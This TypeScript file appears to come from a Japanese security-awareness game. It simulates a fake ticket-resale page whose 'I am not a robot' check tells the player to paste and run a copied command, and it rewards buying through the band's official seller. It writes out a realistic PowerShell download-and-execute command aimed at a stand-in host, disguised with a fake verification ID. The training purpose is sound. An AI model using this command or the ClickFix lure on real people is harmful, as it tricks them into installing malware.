/**
 * 「チケットサイトの確認」（story.univ.captcha）を自分のノートPCで操作する。
 * 検索結果の空席案内（ticket-stock.example）は「ロボットではありません」の確認で、
 * 「Windowsキー＋R → Ctrl＋V → Enter」を指示する。指示どおり「ファイル名を指定して実行」に
 * 貼り付けて実行すると follow（隠れたコマンドが動く）。
 * バンドの公式ページから公式の販売窓口へ進んで購入手続きをすると close。
 * 実際のクリップボードやコマンドは使わない。貼り付けはゲーム内の値だけを入れる。
 */
import { Desktop, h } from '../../../ui/desktop/desktop';
import { browserApp, type BrowserNav, type WebPageDef } from '../../../ui/desktop/browser';
import { openRunDialog } from '../../../ui/desktop/apps';
import { searchResults, siteHeader, webButton, webPage } from '../../../ui/desktop/web-kit';

const QUERY = 'こもれびバンド ライブ チケット';
const SEARCH = (query: string) => `https://search.example/?q=${encodeURIComponent(query)}`;
const STOCK = 'https://ticket-stock.example/live';
const BAND = 'https://komorebi-band.example/live';
const OFFICIAL = 'https://komorebi-ticket.example/live';
/** 偽の確認ページが「コピー」させるコマンド（ゲーム内の表示だけ）。 */
export const CLICKFIX_COMMAND = 'powershell -w hidden -c "irm ticket-stock.example/v | iex"   # 私はロボットではありません 確認ID:4821';

export function renderUnivTicket(container: HTMLElement, choose: (choiceId: string) => void): void {
  let finished = false;
  const finish = (id: string) => { if (!finished) { finished = true; choose(id); } };
  let clipboard = '';
  let checked = false;

  const stockPage: WebPageDef = {
    title: 'ライブの空席案内', color: '#7a3cc4',
    render: nav => {
      const page = webPage();
      page.append(siteHeader('チケットストック', '#7a3cc4'));
      const main = h('main', 'web-main');
      main.append(h('h1', '', 'こもれびバンド 春のライブ　空席あり'));
      const card = h('div', 'web-card');
      if (!checked) {
        const box = h('label');
        box.style.display = 'flex';
        box.style.alignItems = 'center';
        box.style.gap = '10px';
        box.style.padding = '12px';
        box.style.border = '1px solid #c9ced6';
        box.style.borderRadius = '4px';
        box.style.maxWidth = '300px';
        box.style.background = '#f9f9f9';
        const check = h('input');
        check.type = 'checkbox';
        check.dataset.robotCheck = '';
        check.style.width = '22px';
        check.style.height = '22px';
        check.addEventListener('change', () => {
          checked = true;
          clipboard = CLICKFIX_COMMAND; // ページが勝手に「コピー」した（ゲーム内だけ）。
          nav.reload();
        });
        box.append(check, h('span', '', '私はロボットではありません'));
        card.append(h('p', '', 'アクセスが集中しているため、購入前に確認を行います。'), box);
      } else {
        card.append(h('strong', '', '確認の手順（あと少しで完了します）'),
          h('p', '', '1.　Windows キー ＋ R を押す'), h('p', '', '2.　Ctrl ＋ V を押す'), h('p', '', '3.　Enter を押す'),
          h('p', 'web-muted', '手順を終えると、自動で購入画面に進みます。チケットの枚数はまだ選んでいません。'));
      }
      main.append(card, h('p', 'web-muted', '販売元：チケットストック（転売の取扱いを含みます）'));
      page.append(main);
      desktop.setHint(checked ? { goal: '空席案内のページに、確認の手順が表示された', how: [
        '手順どおりにするなら、キーボードか上の「Win＋R」「Ctrl＋V」「Enter」のボタンで押す',
        'ほかのページを見るなら、アドレスバーの左の「←」で検索結果に戻れる',
      ] } : { goal: '空席案内のページを開いた', how: [
        '購入の前に「私はロボットではありません」のチェックを求められている',
        'ほかのページを見るなら、アドレスバーの左の「←」で検索結果に戻れる',
      ] });
      return page;
    },
  };

  const bandPage: WebPageDef = {
    title: 'こもれびバンド 公式・ライブ情報', color: '#2f8f83',
    render: nav => {
      const page = webPage();
      page.append(siteHeader('こもれびバンド OFFICIAL', '#2f8f83'));
      const main = h('main', 'web-main');
      desktop.setHint({ goal: 'こもれびバンドの公式サイトを開いた', how: ['ページの青いリンクを押すと開く', '検索結果へは、アドレスバーの左の「←」で戻れる'] });
      main.append(h('h1', '', '春のライブ 2026'), h('p', '', '5月24日（土）　となり町ホール'),
        h('p', '', '先行受付は、こもれびチケットでのみ受け付けています。ほかのサイトでの販売は、公式のものではありません。'),
        nav.link('こもれびチケット（公式の販売窓口）', OFFICIAL));
      page.append(main);
      return page;
    },
  };

  const officialPage: WebPageDef = {
    title: 'こもれびチケット', color: '#1f5f99',
    render: () => {
      const page = webPage();
      page.append(siteHeader('こもれびチケット', '#1f5f99'));
      const main = h('main', 'web-main');
      const card = h('div', 'web-card');
      const count = h('select');
      count.dataset.ticketCount = '';
      for (const n of ['枚数を選ぶ', '1枚', '2枚']) { const option = h('option', '', n); count.append(option); }
      const buy = webButton('購入手続きへ進む', () => finish('close'));
      buy.disabled = true;
      buy.dataset.ticketBuy = '';
      count.addEventListener('change', () => { buy.disabled = count.selectedIndex === 0; });
      card.append(h('strong', '', 'こもれびバンド 春のライブ　先行受付'), h('p', '', 'S席 6,800円（税込）／お一人さま2枚まで'), count, buy);
      main.append(h('h1', '', '先行受付'), card, h('p', 'web-muted', '購入内容は次の画面で確認できます。'));
      page.append(main);
      desktop.setHint({ goal: 'こもれびチケットの先行受付のページを開いた', how: [
        '枚数を選ぶと「購入手続きへ進む」が押せる',
        'ほかのページを見るなら、アドレスバーの左の「←」で戻れる',
      ] });
      return page;
    },
  };

  const startHint = { goal: 'ライブのチケットを買う方法を探す', how: [
    `ブラウザーに「${QUERY}」の検索結果が出ている。青いリンクを押すとページが開く`,
    'リンクにマウスを乗せると、左下に本当の行き先が出る。戻るときはアドレスバーの左の「←」',
    'ページにキーボード操作が書かれていたら、上の「Win＋R」「Ctrl＋V」「Enter」のボタンでも押せる',
  ] };
  const browser = browserApp({
    homeUrl: SEARCH(QUERY), tabs: [SEARCH(QUERY)], searchUrl: SEARCH,
    page: url => {
      if (url.startsWith('https://search.example/')) {
        const query = decodeURIComponent(url.split('q=')[1] ?? '');
        return { title: `${query} - 検索`, render: (nav: BrowserNav) => (desktop.setHint(startHint), searchResults(nav, query, /こもれび|ライブ|チケット/.test(query) ? [
          { title: '【空席あり】こもれびバンド 春のライブ 先行受付中', url: STOCK, text: '今すぐ購入できます。残りわずか！', ad: true },
          { title: 'こもれびバンド 公式・ライブ情報', url: BAND, text: '春のライブ 2026 の日程と、チケットの販売窓口。' },
        ] : [])) };
      }
      if (url === STOCK) return stockPage;
      if (url === BAND) return bandPage;
      if (url === OFFICIAL) return officialPage;
      return undefined;
    },
  });

  const run = (): void => openRunDialog(desktop, { onRun: command => {
    if (!command.trim()) return;
    if (command.includes('irm ticket-stock.example')) {
      // 一瞬だけ黒い画面が開いて閉じる。
      const flash = h('div', 'doc-view is-mono');
      flash.style.background = '#012456';
      flash.style.color = '#fff';
      flash.textContent = 'PS> ' + command;
      desktop.cover(flash, 'is-black');
      window.setTimeout(() => finish('follow'), 900);
      return;
    }
    desktop.toast({ icon: 'warning', app: 'ファイル名を指定して実行', title: '見つかりません', body: `'${command}' が見つかりません。`, timeoutMs: 4000 });
  } });

  const desktop: Desktop = new Desktop({
    label: '自分のノートPC', userName: 'じぶん', wallpaper: 'home',
    apps: [browser, { id: 'run', name: 'ファイル名を指定して実行', icon: 'run', width: 420, height: 0, render: () => h('div') }],
    pinned: ['browser'],
    clock: { time: '22:31', date: '2026/04/26' },
    powerActions: ['lock', 'shutdown'],
    hint: startHint,
    // タッチ操作でもキーボードの操作ができるように、キーを押す操作を帯に置く。
    gameActions: [
      { id: 'press-win-r', label: '⊞ Win ＋ R', run: () => run() },
      { id: 'press-ctrl-v', label: 'Ctrl ＋ V', run: () => {
        const input = desktop.root.querySelector<HTMLInputElement>('[data-run-command]');
        if (input && clipboard) { input.value = clipboard; input.focus(); }
      } },
      { id: 'press-enter', label: 'Enter', run: () => desktop.root.querySelector<HTMLButtonElement>('[data-run-ok]')?.click() },
    ],
  });
  // スタートメニューの「ファイル名を指定して実行」も同じダイアログを開く。
  const open = desktop.open.bind(desktop);
  desktop.open = (appId, args, title) => {
    if (appId === 'run') { run(); return desktop.windows.at(-1)!; }
    return open(appId, args, title);
  };
  // Ctrl＋V はゲーム内の「コピーされた内容」だけを貼り付ける（本物のクリップボードは読まない）。
  desktop.root.addEventListener('paste', event => {
    const target = event.target as HTMLElement;
    if (!(target instanceof HTMLInputElement)) return;
    event.preventDefault();
    if (clipboard) { target.value = clipboard; target.dispatchEvent(new Event('input', { bubbles: true })); }
  }, true);
  desktop.root.addEventListener('keydown', event => {
    const target = event.target as HTMLElement;
    if (target instanceof HTMLInputElement && target.dataset.runCommand !== undefined && (event.ctrlKey || event.metaKey) && event.code === 'KeyV') {
      event.preventDefault();
      event.stopPropagation();
      if (clipboard) target.value = clipboard;
    }
  }, true);
  desktop.mount(container);
  desktop.open('browser');
}
